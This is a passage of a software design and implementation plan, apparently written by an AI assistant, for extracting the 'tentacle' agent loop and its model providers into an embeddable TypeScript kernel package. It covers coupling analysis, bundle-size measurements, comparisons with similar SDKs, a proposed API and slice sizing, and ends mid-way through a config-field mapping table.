# feat/tentacle-devkit — Publish tentacle's agent core as an embeddable TypeScript devkit

> **Status:** implementation (owner verdict 2026-12-26: build now — promoted from `docs/eval/`)
> **Branch:** `feat/tentacle-devkit`
> **Size:** L, split into slices S0–S4 (each sized in «Implementation») · **Blast:** load-bearing (S1, S2a, S2b) · **Suited:** strong model + mandatory fresh-context Review for the load-bearing slices; S0 any model
> **Changelog:** `changelog.d/tentacle-devkit.added.md` (S3, when the package goes public); S0–S2b none

## Context

*— claude-opus-5-5, 2026-12-26*

### The question (owner 2026-12-26)

Should tentacle publish a **devkit**: its agent core as a stable, embeddable
TypeScript package? Example user: someone building a React/Vite web app with
an AI chat loop and tool calls, who reuses tentacle's loop instead of
LangChain or writing their own.

**Binding scope.** The devkit base is ONLY:

1. Model API support, streaming: OpenAI-compatible and Anthropic.
2. The core agent loop: turns, tool calls, tool results, stop conditions,
   errors/retries, cancellation.
3. Vision: image inputs.
4. Tool definitions: schemas + handlers.

**Out of scope:** browser, desktop, voice, apps, pods/containers,
daemon/RPC, TUI, MCP, session persistence, the decision guard, every other
accessory. Permissions: at most a plain callback hook.

**Owner's rule:** no devkit without a concrete first app.

**Evidence method.** Every code claim below was checked in the source on
2026-12-26 (`file:line`). The bundle sizes come from a repro (below).

---

### 1. What the devkit needs today, and where it is tangled

#### 1a. What already fits

| Need | Where it lives | Fit |
|---|---|---|
| Provider contract | `ModelProvider` `packages/core/src/model.ts:385`; `ChatRequest` `:311`; `StreamEvent` `:284` (`text`/`reasoning`/`tool_call`/`done`) | Good. Small, streaming, `AbortSignal` on the request (`:311` block). |
| OpenAI-compatible provider | `OpenAIProvider` `packages/providers/src/openai-provider.ts:248`, config `:84` (`baseURL`, `model`, `apiKey?`, `fetch?`, `images?` …) | Good. It is `fetch`-based, and `fetch` can be injected. |
| Anthropic provider | `AnthropicProvider` `packages/providers/src/anthropic-provider.ts:141`, config `:78`, `fetch` injection `:102-103`, `:156` | Good. |
| Retries | `RetryingModelProvider` / `RetryPolicy` `packages/providers/src/retry.ts:92`, used by `createModelProvider` `packages/providers/src/select-provider.ts:78` | Good. Retries happen at the provider layer, not in the loop. |
| Tool-call stream assembly | `ToolCallAssembler` `packages/providers/src/tool-call-stream.ts` | Good. |
| Vision on the wire | `packages/providers/src/images.ts` | Mostly fits. See the couplings below. |
| Tool shape | `Tool<Input>` `packages/core/src/tool.ts:246` (`name`, `description`, Zod `inputSchema`, `permission`, `execute(input, ctx)`); `ToolResult` `:96` | Usable, but the type is wide (see below). |
| Loop | `Agent.run` / `runMessages` `packages/agent/src/agent.ts:1880`, `:1905`; stop reasons `AgentStopReason` `:166` (`end_turn`, `cancelled`, `max_iterations`, `max_token_budget`); round loop `:2175` | The logic is right. The packaging is not. |
| Permission hook | `PermissionRequester` `packages/core/src/permission.ts:480`; `allowAll` `:486`; `AgentConfig.requestPermission?` `packages/agent/src/agent.ts:783` | Already a plain async callback. This matches the owner's "at most a callback". |

#### 1b. Concrete coupling points (what blocks a clean embed)

| # | Coupling | Evidence | Why it matters |
|---|---|---|---|
| C1 | The loop is one 4,291-line class with ~40 config fields | `packages/agent/src/agent.ts` (4,291 lines); `AgentConfig` `:753` includes `jobs`, `agentJobs`, `skills`, `skillListing`, `capabilities`, `autoCompact`, `contextReset`, `subagentExecution`, `grants`, `spillScope`, `toolOutput`, `hooks`, `artifacts`, `trace`, … | The scoped kernel (stream → tool calls → results → loop) is a small part. It is mixed with skills, compaction, sub-agents, workflows and jobs. |
| C2 | `env: ExecutionEnvironment` is **required** | `AgentConfig.env` `packages/agent/src/agent.ts:763`; `ToolContext.env` `packages/core/src/tool.ts:180` block; the interface has `exec`, `readFile`, `writeFile` `packages/core/src/execution.ts:87-90` | A web app has no shell or workspace. A devkit user would have to pass a dummy one. |
| C3 | `tools` must be a `ToolRegistry` from `@tentacle/tools` | `AgentConfig.tools` `packages/agent/src/agent.ts:762`; import `:78-86`; `ToolRegistry` `packages/tools/src/registry.ts:12` | Importing `@tentacle/tools` pulls in browser, desktop, mermaid, pdfjs and linkedom (`packages/tools/package.json` deps; barrel `packages/tools/src/index.ts:30-47`). |
| C4 | The loop imports out-of-scope names | `agent.ts` imports `BROWSER_TOOL_NAMES`, `DESKTOP_TOOL_NAMES`, `SENSOR_TOOL_NAMES`, `WORKFLOW_TOOL_NAME`, `MOVE_SESSION_TOOL_NAME`, `SCHEDULE_*`, `voiceReasoning`, `withSpokenLine` (from `@tentacle/core` / `@tentacle/tools`) | Out-of-scope features are known by name inside the loop. |
| C5 | `@tentacle/config` dependency for one constant | `packages/agent/src/agent.ts:2` (`DEFAULT_MAX_ITERATIONS`, `SkillInfo`); also `packages/agent/src/capabilities.ts:21` | It is small, but it drags in the config package (0.58 MB in the bundle). |
| C6 | The agent package depends on `exec` and A2A | `packages/agent/package.json` (`@tentacle/exec`, `@a2a-js/sdk`); `judgePathPrivate` from `@tentacle/exec` in `packages/agent/src/tool-output.ts:29`; `node:fs`/`node:os` in `tool-output.ts:16-26` | `exec` imports `bun:ffi` (`packages/exec/src/win-acl.ts:8`). So the agent cannot even be bundled for a browser (repro below). |
| C7 | `@tentacle/core` is a barrel of everything | `packages/core/src/index.ts`: ~75 `export *` lines, including `voice`, `sensors`, `desktop-*`, `scene3d`, `chart`, `pdf-*`, `workflow-*` | The 0.83 MB core bundle is mostly out-of-scope code. |
| C8 | `ChatMessage` carries ~15 tentacle-specific fields | `packages/core/src/model.ts:33-137` (`spill`, `durationMs`, `denialReply`, `contextUsage`, `dateStamp`, `note`, `media`, `compacted`, `scheduled`, `thought`, `reasoning`, …) | A public type with those fields freezes internal design. Each future change to them becomes a semver event. |
| C9 | `Tool` / `ToolContext` carry tentacle-specific fields | `Tool` `packages/core/src/tool.ts:246` (`mcpServer`, `spawnKind`, `concurrency`, `offered`, `offerNotice`); `ToolContext` `:180` (`jobs`, `steer`, `artifacts`, `pathLocks`, `browserSecrets`, …) | Same freeze risk as C8. |
| C10 | `ChatRequest` has laptop-only knobs | `priority`, `onSlot`, `reasoning: "off"` (voice) in `packages/core/src/model.ts:311` block | Harmless, but they would leak into the public surface. |
| C11 | Providers: one Node-only module, one desktop name | `node:net` `packages/providers/src/connect-timeout.ts:12` (breaks a browser bundle); `DESKTOP_FRAME_TOOL_NAMES` imported in `packages/providers/src/images.ts:22`; `node:crypto` `images.ts:20` | Small and fixable. The two core providers themselves have no `node:` import. |
| C12 | Vision needs an `AttachmentSource` | `ChatRequest.attachments` → `AttachmentSource.read(ref)` `packages/core/src/model.ts:381`; `AttachmentRef` comes from `@tentacle/protocol` (`model.ts:9`) | This is a good design (refs, not bytes), but a devkit user needs a simple "here are the bytes" path too. |
| C13 | Tool schemas: Zod 3 + `zod-to-json-schema` | `packages/tools/src/registry.ts:10`, `:64`; pinned `zod 3.25.76` | A consumer on Zod 4 hits a version clash. Accept plain JSON Schema as well. |

**Repro (2026-12-26),** run from `.tentacle/tmp/tentacle-devkit/`:

```
$ bun build ../../../packages/<pkg>/src/index.ts --target=<t> --outdir=out-<pkg>
providers  bun:     0.36 MB
providers  browser: FAIL — node:net, packages/providers/src/connect-timeout.ts:12
core       browser: 0.83 MB
agent      bun:     9.25 MB
agent      browser: FAIL — "Browser build cannot import Bun builtin: bun:ffi"
                    at packages/exec/src/win-acl.ts:8

# agent (bun) bundle by input package, MB (metafile):
2.82 mermaid · 1.32 @mermaid-js/parser · 1.21 core · 1.13 cytoscape
0.85 tools · 0.72 agent · 0.60 katex · 0.58 config · 0.54 protocol
0.34 cssomnom · 0.30 pdfjs-dist · 0.27 layout-base · 0.24 @a2a-js/sdk
```

**Reading.** The provider layer is close to embeddable today. The loop is
not: about 7 MB of its 9.25 MB is diagram, PDF and DOM code the scope
excludes. Of the agent package's own code, the scoped part is a small
fraction.

---

### 2. Minimal public API, and where the loop runs

#### Where it runs

- **Server only for cloud keys.** The loop runs in a server route (Vite
  dev-server middleware, Hono/Express/Bun server, edge function). The React
  app talks to that route. **API keys never reach the browser.** pi-ai says
  the same thing in its docs [https://github.com/earendil-works/pi,
  packages/ai/README "Browser Usage", read only as a summary — unverified
  verbatim].
- **Local OpenAI-compatible endpoint** (llama.cpp, vLLM, Ollama on
  `localhost`): there is no secret, so running the loop in the browser is
  possible. The provider is `fetch`-based, so it works once C11 is fixed.
  Two catches: the local server must send CORS headers, and the tool
  handlers then run in the browser too. Supported, but not the default.
- Runtime targets: Node ≥ 20, Bun, Deno, edge (Web `fetch` + `ReadableStream`
  only, no `node:*`). This rules out C6 and C11 in the devkit.

#### Types and functions (the whole surface)

```ts
// Models
createOpenAICompatible(opts: { baseURL: string; model: string; apiKey?: string; fetch?: typeof fetch; retry?: RetryPolicy }): Model
createAnthropic(opts: { model: string; apiKey: string; baseURL?: string; maxTokens?: number; fetch?: typeof fetch; retry?: RetryPolicy }): Model
interface Model { id: string; stream(req: ModelRequest): AsyncIterable<ModelEvent> }   // = today's ModelProvider, trimmed

// Messages (a narrow public type, NOT today's ChatMessage)
type Message =
  | { role: "system" | "user"; content: string | ContentPart[] }
  | { role: "assistant"; content: string; toolCalls?: ToolCall[] }
  | { role: "tool"; toolCallId: string; content: string | ContentPart[]; isError?: boolean };
type ContentPart = { type: "text"; text: string } | { type: "image"; data: Uint8Array | string; mimeType: string };

// Tools
defineTool<I>(t: { name: string; description: string; input: ZodType<I> | JsonSchema;
                   run(input: I, ctx: { signal: AbortSignal; toolCallId: string }): Promise<string | ToolOutput> }): ToolDef

// Loop
runAgent(opts: {
  model: Model; messages: Message[]; tools?: ToolDef[]; system?: string;
  maxRounds?: number;                                  // stop condition
  signal?: AbortSignal;                                // cancellation
  approve?: (call: ToolCall) => Promise<boolean | { deny: string }>;   // the only permission hook
}): AgentRun   // AsyncIterable<AgentEvent> & { result: Promise<{ messages: Message[]; stop: StopReason; usage: Usage }> }

type AgentEvent = { type: "text" | "reasoning"; delta: string } | { type: "tool_start"; call: ToolCall }
                | { type: "tool_result"; callId: string; content: string; isError: boolean }
                | { type: "usage"; usage: Usage } | { type: "retry"; attempt: number; error: string }
                | { type: "turn_end"; stop: StopReason };
type StopReason = "end_turn" | "max_rounds" | "cancelled" | "length" | "error";
```

Errors: an error from the model (after retries) ends the run with
`stop: "error"` and `result` rejects with a typed error. A tool that throws
becomes `tool_result` with `isError: true`, and the loop goes on. The model
sees the error. This is tentacle's current behaviour.

#### Usage: a server route behind a React/Vite app (~30 lines)

```ts
// server/chat.ts — runs on the server (Hono shown; any fetch-style handler works)
import { Hono } from "hono";
import { z } from "zod";
import { createAnthropic, createOpenAICompatible, defineTool, runAgent, type Message } from "<devkit>";

const model = process.env.LOCAL_LLM_URL
  ? createOpenAICompatible({ baseURL: process.env.LOCAL_LLM_URL, model: "local" }) // no key needed
  : createAnthropic({ model: "claude-sonnet-5-6", apiKey: process.env.ANTHROPIC_API_KEY ?? "" });

const getOrder = defineTool({
  name: "get_order",
  description: "Look up an order by id",
  input: z.object({ id: z.string() }),
  run: async ({ id }, { signal }) => JSON.stringify(await db.orders.find(id, { signal })),
});

const app = new Hono();
app.post("/api/chat", async (c) => {
  const { messages } = await c.req.json<{ messages: Message[] }>();   // may hold image parts
  const run = runAgent({
    model, messages, tools: [getOrder], maxRounds: 8,
    system: "You are the shop's support assistant.",
    signal: c.req.raw.signal,                      // client disconnect → cancel the loop
  });
  const body = new ReadableStream({
    async start(ctrl) {
      for await (const ev of run) ctrl.enqueue(new TextEncoder().encode(`data: ${JSON.stringify(ev)}\n\n`));
      ctrl.close();
    },
  });
  return new Response(body, { headers: { "content-type": "text/event-stream" } });
});
export default app;
```

The React side reads the SSE stream with `fetch` and renders `text` and
`tool_*` events. A React hook (`useAgentChat`) is optional and comes later.
It is **not** part of the base scope.

---

### 3. How comparable projects do it

| Project | Shape | Does well | We would do differently |
|---|---|---|---|
| **pi** (`pi-ai` + `pi-agent-core`, MIT; repo now `earendil-works/pi`, npm `@earendil-works/*`) — https://github.com/earendil-works/pi | Two layers: a multi-provider LLM API (`pi-ai`), then an agent runtime (`pi-agent-core`) with an `Agent` class plus low-level `agentLoop` / `agentLoopContinue`. Events `agent_start … turn_end … tool_execution_*`; `agent.abort()`; tools get a `signal`. Images as `{type:"image", data, mimeType}`. Schemas are JSON Schema (own builders or TypeBox; no Zod mentioned). Lists "any OpenAI-compatible API: Ollama, vLLM, LM Studio". | Almost exactly the owner's scope, split into two layers. Small. Powers a real coding agent, so the loop is not a demo. | Nothing important in the scope. Our edge would be local-server handling (context-window probing, local gate, retry tuned for llama.cpp/vLLM). That is a thin edge. |
| **Vercel AI SDK** (`ai`, Apache-2.0 — licence unverified on this pass) — https://ai-sdk.dev/resources/recipes/next/call-tools-multiple-steps.md, https://app.unpkg.com/ai@7.0.14/files/docs/03-agents/04-loop-control.mdx | `streamText({ model, tools, stopWhen: stepCountIs(n) })`; default cap `stepCountIs(20)` when tools are passed; `stopWhen` takes an array (`hasToolCall`, …); `toUIMessageStreamResponse()` + `useChat` (`@ai-sdk/react`) on the client. | The best React/Vite story: server route + client hook + stream protocol, all designed together. Many providers. Huge user base. | It is the obvious default for the owner's example user. A tentacle devkit would compete head-on with it and would lose on ecosystem. |
| **OpenAI Agents SDK (JS)** (`@openai/agents`, MIT) — https://openai.github.io/openai-agents-js/guides/models, https://github.com/openai/openai-agents-js | `Agent` + `run()`; `tool()` with Zod; handoffs, guardrails, tracing. Non-OpenAI models through a custom `ModelProvider` or the AI SDK adapter (https://openai.github.io/openai-agents-js/extensions/ai-sdk). `setOpenAIAPI('chat_completions')` and a `baseURL` option exist [read as a summary — unverified verbatim]. | Clear agent primitives; Zod tools; good tracing. | OpenAI-first. A local Chat Completions endpoint works only indirectly [unverified]. More concepts than the owner's scope. |
| **Claude Agent SDK** (`@anthropic-ai/claude-agent-sdk`) — https://code.claude.com/docs/en/agent-sdk/overview, https://code.claude.com/docs/en/agent-sdk/custom-tools | "A library that runs the Claude Code binary". Custom tools via `tool()` + `createSdkMcpServer()` (in-process), passed as `mcpServers` to `query()`; names become `mcp__<server>__<tool>`. Governed by Anthropic's Commercial Terms. | Full agent harness (files, shell, permissions) as a library. | A different product: a full harness, Claude-only (in practice), not a light loop for a web route. It is not a fair comparison for the scoped devkit. |

**Is the gap worth it?** In the owner's scope, **no gap is visible**.
pi-agent-core already covers the scope as a small, MIT, two-layer package.
The Vercel AI SDK covers it with a far better React story. The only
tentacle-specific value is **local-model robustness** (OpenAI-compatible
quirks, context-window probing, retry). That is real, but narrow. It is
also mostly in `@tentacle/providers`, which is the cheap part to extract.

Sources: also https://nader.substack.com/p/how-to-build-a-custom-agent-framework
and https://flaviocopes.com/vercel-ai-sdk/ (community; used only to cross-check).

---

### 4. Package / extraction shape

| Option | What it means | Verdict |
|---|---|---|
| A. Re-export from today's packages | `@tentacle/devkit` re-exports `Agent`, `ModelProvider`, `Tool` … | **Reject.** It ships C1–C10 as public API: a 9 MB, Bun-only bundle that cannot run in a browser or on edge, and it freezes ~40 internal config fields under semver. |
| B. A fork: a new small loop next to `Agent` | A clean `runAgent` written fresh; tentacle keeps its own loop | **Reject.** Two loops drift. It breaks the "one session path" spirit of AGENTS §7. |
| **C. Extract a kernel that tentacle itself consumes** | A new dependency-free package (no `@tentacle/*` deps, Web APIs only, Zod optional) holds the model contract, the two providers, the tool-call assembler, the retry, the image wire mapping and the round loop. `@tentacle/providers` and `@tentacle/agent` are rebuilt ON it: the big `Agent` becomes the kernel + tentacle's extensions (compaction, skills, jobs, sub-agents, workflows, spill), attached through hooks. | **The only acceptable shape.** ONE loop. But it is a refactor of the agent loop, an AGENTS §7 load-bearing area. |

**What C costs.**

- **The hard part is the seam, not the package.** The kernel needs hooks
  for what tentacle adds per round: steering drain, compaction, context
  recovery, spill/result transforms, permission gate, sub-agent events.
  Today those live inline in `runTurn` (`agent.ts:1924` onward). Each hook
  becomes public API, or stays internal behind a second, private entry
  point.
- **Two message types.** Public `Message` (narrow) vs internal `ChatMessage`
  (C8). Either a mapping layer at the boundary, or a generic
  `Message<Extra>`. The mapping must be lossless for the fields the model
  sees (`reasoning`, `contextUsage`, `dateStamp` render into content,
  `model.ts:33-137`).
- **Semver tax.** Today every package is `private: true`, version 0.16.0,
  and the repo changes the loop often (see the many `docs/fix/*` cited in
  `model.ts`). A published `1.x` makes every kernel change a compatibility
  question. Mitigations: stay `0.x` for a long time; publish only the
  narrow API; mark the hook API `@experimental`; keep a public-API snapshot
  test (an api-extractor style report) in `bun run check`.
- **Licence:** Apache-2.0, same as the repo (`LICENSE`; each
  `package.json` already says `"license": "Apache-2.0"`). Add a `NOTICE`
  if needed. No CLA question while the owner is the only author
  [unverified: check for outside contributions first].
- **Naming:** a neutral name with no personal details and no internal
  endpoint or model names (e.g. no `wez-*`, no GPU host names). Candidates:
  `@tentacle/agent-kit`, `tentacle-devkit`. Whether the npm `@tentacle`
  scope is free is **unverified**: check before choosing.
- **Build:** today packages export raw `.ts` (`"exports": {".": "./src/index.ts"}`
  in every `package.json`). A published package needs compiled ESM +
  `.d.ts`, and a CI job that tests it on Node, Bun and one edge runtime.

---

### 5. The first real consumer (owner's rule)

| Candidate | Fit | Weakness |
|---|---|---|
| **1. tentacle itself** (`@tentacle/agent` + `@tentacle/providers` rebuilt on the kernel) | Required anyway by option C. Proves "one loop". | Not an outside app. It proves the seam, not that the public API is useful. It does not satisfy the owner's rule alone. |
| **2. A real React/Vite app the owner wants to build** (e.g. a small support or ops chat with 2–3 business tools, served from a Bun/Hono route, run against the GPU prod endpoint and against Anthropic) | Exactly the target user. Exercises all four scope items: both APIs, the loop, an image upload, custom tools. | It must be a real app with a real need. A demo built to justify the devkit does not count. |
| **3. A small internal tool that today calls a model directly** (e.g. a script or service that would gain from tool calling) | Cheap, real, server-side. | No React side, so it does not test the web story. [No such tool was found in this repo on 2026-12-26: `apps/apps-host` has no model dependency (`apps/apps-host/package.json`); `apps/web` talks to the daemon over RPC.] |

**Recommendation:** candidate **2**, with candidate 1 as the built-in
second consumer. Without a named app for candidate 2, the devkit should not
be started (see §6).

---

### 6. Size, risks, failure modes, recommendation

#### Proposed shape (sketch only — not an approved Implementation)

| Slice | Content | Size | Blast |
|---|---|---|---|
| S0 | Providers cleanup: move `node:net` probe and the desktop name out of the provider core (C11); Web-only providers build for the browser | S | cross-module |
| S1 | New kernel package: model contract, the two providers, assembler, retry, image parts (bytes or `AttachmentSource`), `defineTool` (Zod or JSON Schema). `@tentacle/providers` re-exports it | M | cross-module |
| S2 | Kernel round loop + hook seam; `Agent` rebuilt on it; all existing agent tests stay green unchanged | **L** | **load-bearing** (the agent loop) |
| S3 | Public API freeze at `0.x`: narrow `Message`, `runAgent`, events, API snapshot test, compiled build, Node/Bun/edge CI | M | contained |
| S4 | The first consumer app (candidate 2) built on the published package from outside the monorepo | M | contained |

S2 needs a strong model and a mandatory fresh-context Review (AGENTS §10).
It is the whole cost, and it is also the whole risk.

#### Risks and failure modes

| Risk / failure mode | Effect | How it converges |
|---|---|---|
| Kernel refactor changes loop behaviour (S2) | tentacle regressions: steering, compaction, resume, cancellation | Keep every current `packages/agent` test unchanged; red/green on behaviour diffs; no slice merges until the suite is identical. |
| Hook seam too narrow | tentacle features fall back inline → two loops again | The test: every `AgentConfig` field (`agent.ts:753`) maps to a hook or to a wrapper. List it in the Implementation before S2. |
| Public type freezes internals | Every core change becomes a semver question | Narrow public `Message`; `0.x`; API snapshot test. |
| Key leaks into the browser | Abuse of the user's API key | Docs + example are server-route-first; browser mode only for keyless `localhost` endpoints. |
| Zod version clash | Consumer cannot install | Accept JSON Schema; Zod as an optional peer dependency. |
| Mid-stream disconnect / abort | Half-written assistant message | The kernel keeps today's rule: an aborted round ends as `cancelled`; a tool started but not recorded is reported as such (`agent.ts:335`). |
| No real consumer | A maintained package nobody uses | The owner's rule: S4 is named before S1 starts. |

#### Recommendation: **build later — don't start now.**

1. In the binding scope there is no clear gap. pi-agent-core and the Vercel
   AI SDK already serve the example user well, and the AI SDK serves the
   React side better.
2. The real cost is S2: splitting a 4,291-line, load-bearing loop into a
   kernel + hooks. It only pays off if a real app needs it.
3. No concrete first app exists yet (owner's rule unmet).
4. Cheap, useful now regardless: **S0** (it makes the providers
   Web-runtime clean). It can be a small `fix`/`feat` on its own if the
   owner wants it, with no publishing commitment.
5. Revisit when a named app (candidate 2) exists, or when the agent loop is
   being refactored for internal reasons anyway (then the kernel seam comes
   almost free).

#### Open questions for the owner

1. Is there a real app (candidate 2) you want to build in the next months?
   If not, close this eval as "later".
2. Is local-model robustness (llama.cpp/vLLM quirks) the selling point? If
   yes, a providers-only package (S0 + S1, no loop) may be enough.
3. Do you want S0 done now as a standalone cleanup?
4. Public name and npm scope: is `@tentacle` yours/free?
5. Stability promise: `0.x` with breaking minors, acceptable?

## Implementation

*— claude-opus-5-5, 2026-12-26*

Plan per AGENTS §8/§10, every claim re-checked in the source on 2026-12-26 at
`7fe5bd94e`. Binding scope (owner, «Review»): OpenAI-compatible + Anthropic
APIs, the core loop, vision, tool-call definitions; browser/desktop/accessories
OUT; tentacle consumes the kernel — ONE loop (option C). Working package name:
`packages/kernel` (`@tentacle/kernel`, `private: true` until S3; the public name
is an open owner decision, below).

### Corrections to the Context (the eval was wrong or incomplete here)

1. **C4 is misplaced.** `BROWSER_TOOL_NAMES`, `DESKTOP_TOOL_NAMES`,
   `SENSOR_TOOL_NAMES`, `WORKFLOW_TOOL_NAME`, `MOVE_SESSION_TOOL_NAME`,
   `SCHEDULE_*` are used by `packages/agent/src/subagent.ts`, **not**
   `agent.ts` (`grep` over `agent/src`: only `subagent.ts` matches). `agent.ts`'s
   own out-of-scope names are `browserSwitchesOf` (`agent.ts:65`, used `:1987`),
   `voiceReasoning`/`withSpokenLine` (`:75-76`, used `:2160-2162`, `:2745`),
   `IMAGE_VIEW_TOOL_NAME` (`:37`, `:1396`) and `node:crypto` `randomUUID`
   (`:1`, `:1915`). All of them sit outside the round loop proper or in
   request projection — they become tentacle-side hooks, never kernel code.
2. **C1 numbers.** `AgentConfig` has **37** fields (`agent.ts:753-967`), not
   ~40. `runTurn` is `agent.ts:1924-2858` (935 lines); `runToolCalls`
   `:3122`, `runGroup` `:3318`, `authorizeCall` `:4095`, `executeCall` `:4155`.
3. **C7.** `packages/core/src/index.ts` has **92** `export *` lines, not ~75.
4. **C11 is incomplete.** Besides `node:net` (`connect-timeout.ts:12`) and
   `node:crypto` (`images.ts:20`), `images.ts:478` uses the Node global
   `Buffer`, and the sha-256 check `images.ts:475` is SYNCHRONOUS — its Web
   equivalent (`crypto.subtle.digest`) is async; the enclosing function already
   awaits (`images.ts:474`), so the change is local. Also Node-only, outside the
   kernel: `list-models.ts:108` (`Buffer`), `connect-timeout.ts:124`
   (`process.env`), `decision-http.ts:13` (`node:crypto`, the decision guard —
   out of scope). The eval's browser repro passed `node:crypto` only because
   Bun's browser target polyfills it; an edge runtime does not.
5. **C10 is smaller.** `ChatRequest.priority` / `onSlot` are read only by
   `providers/src/local-gate.ts:198-201` (tentacle's local gate), never by the
   two providers — they stay on tentacle's request type, not the kernel's.
6. **C13 is half-done already.** `Tool.jsonSchema?` exists
   (`core/src/tool.ts:257`) and `ToolRegistry.definitions` uses it verbatim
   (`tools/src/registry.ts:62-64`); only VALIDATION still needs Zod
   (`registry.ts` `inputSchema.safeParse`, in `execute` `:73` onward).
7. **The "lossless mapping" worry (§4 «Two message types») is mostly moot.**
   `contextUsage`/`dateStamp` are rendered into content agent-side
   (`agent/src/context-awareness.ts:59-77`, `renderForModel`), inside
   `requestHistory` (`agent.ts:1371-1384`). The providers read only
   `attachments` and `reasoning` off a message beyond role/content/tool fields
   (`grep` of `openai-provider.ts`/`anthropic-provider.ts`/`images.ts`). So the
   kernel's message type needs 7 fields, and every other `ChatMessage` field
   (`model.ts:33-137`, 17 in all) stays tentacle's.
8. **Consumer timing.** The risk table's "S4 is named before S1 starts" is
   superseded by the owner verdict: the first outside consumer is decided
   **before S4**.

### Load-bearing assumption

**Every event the round loop yields and every message it pushes happens at one
of a fixed set of round boundaries, so the loop can move into a kernel
generator whose hooks run exactly there and `yield*` their own events — with
the event order, the pushed messages and the requests sent unchanged, and with
no `await` added between the last steering drain and `turn_end`.**

Evidence (`agent.ts`):

| Boundary | Where today | What tentacle does there |
|---|---|---|
| turn prelude | `:1935-2174` | resume shape check `:1935-1940`, budgets `:1944-1952`, `agentJobs.userMessage` `:1959`, `ToolContext` `:1979-1987`, hook runner `:2009-2013`, resumed round `:2025`, user skill `:2037`, exit flush `:2044`, `turn_start` hooks `:2087-2143`, image save `:2171-2173` |
| round top | `:2175-2230` | cancel check `:2177`, server window `:2184`, steering drain `:2192`, mid-turn notes `:2200`, capability snapshot + tool projection `:2212-2213`, offer notices `:2217`, prune + context line `:2226-2227` |
| request build | `:2231-2302` | projected history `:2231`, request `:2238-2240`, budget plan `:2250`, pre-flight recovery `:2256-2298`, `maxTokens` clamp `:2300` |
| per stream event | `:2324-2351` | observers only (`ThinkingClock`, `ModelRoundTrace` `:2325-2326`), usage anchor/spend `:2343-2344`; kernel-generic: text/reasoning/tool_call/usage |
| stream error | `:2353-2432` | cancel `:2359`, leak re-ask `:2371`, keep streamed text `:2389`, server-refused context → recovery ladder `:2396-2430` |
| stream end | `:2440-2534` | cancel, `other` → `ModelStreamCutError` `:2450`, `length` → ladder `:2469-2513`, cut tool call `:2520` |
| commit | `:2546-2573` | assistant push with tentacle facts (`thinking.fact()`, reasoning echo) `:2551`, `history_commit` `:2573` |
| would-end | `:2575-2680` | `turn_end` hook continue (awaited BEFORE the drain) `:2582-2603`; **sync window** late drain → `turn_end` `:2605-2680`; truncation re-ask, empty nudge, `empty_turn`, budget stop |
| tool round | `:2683-2694` | `runToolCalls` → `"context_reset"` moves `budgetFrom` |
| cap / final | `:2697-2850` | cancel, cap reason `:2706`, no-tools final request `:2736-2786`, final drain `:2843`, `turn_end` `:2850` |

The awaits inside the per-event and commit boundaries are only the provider
stream itself; every tentacle addition is either before the request, an
observer of events, a decision at stream end/error, or the tool round. The one
hard constraint — the no-await window `:2605-2616`, pinned by
`packages/daemon/test/integration.test.ts:475` — is satisfied by typing BOTH hooks that run
inside it as synchronous — `drain` (`() => readonly T[]`) and
`betweenRounds` (`flushMidTurn` runs in the window, `:2618`) — and keeping the
kernel's would-end path free of `await` after them. The property is "no
**macrotask** fits" (what the daemon test pins): `yield`s DO sit inside the
window today (`steerEvent` `:2620-2623`, `:2843-2846`), so microtask gaps are
inherent and are not what is protected. **Proved before S2 code** by
the golden traces (Tests, S2a step 1), which record events + pushed messages +
requests on the UNCHANGED loop; the refactor must keep them byte-identical.

### Preconditions (verified)

- Two production constructors only: `cli/src/wiring.ts:1862` and
  `agent/src/subagent.ts:617`. Everything else is tests (~270 test files call
  `new Agent(`; 271–275 depending on the grep — not load-bearing). `Agent`'s public API (`run` `:1880`, `runMessages` `:1905`,
  the methods `:1179-1880`) does not change in any slice.
- The provider contract is small: `ModelProvider` `core/src/model.ts:385`
  (`id`, `stream`, `countTokens?`, `maxOutputTokens?`, `serverContextWindow?`),
  `ChatRequest` `:311`, `StreamEvent` `:284`, `ToolCall` `:26`. The pod's
  `ProxyModelProvider` implements the same interface (AGENTS §7 «Model stays on
  the laptop»): moving the type with a re-export keeps it identical.
- Provider deps: `@tentacle/core` + `@tentacle/protocol` only
  (`providers/package.json`). The core helpers the providers import are pure:
  `tool-call-leak.ts` and `dsml.ts` have no imports; `wireArguments`
  (`history-validity.ts`) imports only `model.ts` types; `tokenCount`
  (`model.ts`); `attachmentLabel` / `imageOverCapReason`
  (`attachments.ts` / `image-file.ts` + `image-sniff.ts`, `jpeg-decode.ts`).
- `AttachmentRef` is a Zod-inferred type in `protocol/src/attachment.ts:52-72`
  (`id`, `mimeType`, `size`, `name?`). The kernel declares the same shape as a
  plain interface; the protocol schema stays the wire truth.
- `DEFAULT_MAX_ITERATIONS = -1` (`config/src/defaults.ts:13`) is the only
  config symbol the loop needs (`agent.ts:2`, `:1944`).
- Bounds the kernel inherits verbatim: `MAX_EMPTY_CONTINUES = 2` `:305`,
  `MAX_HOOK_CONTINUES = 3` `:307`, `CONTINUE_NUDGE` `:309`,
  `MAX_LEAK_REASKS = 1` `:311`, `MAX_TRUNCATION_REASKS = 1` `:317`,
  `AgentStopReason` `:166`.
- Tool shape: `Tool` `core/src/tool.ts:246` (`name`, `description`,
  `inputSchema`, `jsonSchema?` `:257`, `permission`, `execute`, plus
  tentacle's `mcpServer`/`offered`/`offerNotice`/`concurrency`/`spawnKind`);
  `ToolRegistry` `tools/src/registry.ts:12` (`get`, `list`, `definitions`,
  `execute`; `agent.ts` calls `get` ×11, `definitions` ×4, `execute` ×1,
  `replace` ×1).
- Test base: `packages/agent/test` = 111 files, ≈1370 `test(` calls (1369 by
  `cat | grep -c`, 1370 by the reviewer's count; recounted at execution start); scripted
  provider pattern `agent/test/agent.test.ts:16` (`ScriptedProvider`).

### `AgentConfig` → kernel mapping (all 37 fields; required before S2)

Legend: **K** = a kernel option/hook the kernel defines (generic, devkit-usable);
**W** = tentacle-side wrapper code (stays in `@tentacle/agent`, the kernel never
sees it); **X** = the S2b executor hooks.

| # | Field (`agent.ts`) | Read at | Maps to |
|---|---|---|---|
| 1 | `model` `:754` | `:2324`, `:2786`, `:2300`, `:2475` | **K** `model` (the contract moves to the kernel; core re-exports) |
| 2 | `modelId` `:761` | `mainModelId` `:1231` | **W** (sub-agent label; not the loop) |
| 3 | `tools` `:762` | `get` `:2218`, `:3130-3134` …, `definitions` | **K** `toolsForRound()` hook returns the round's `ToolDefinition[]` (tentacle: `projectedTools` `:1306`); execution via **X** |
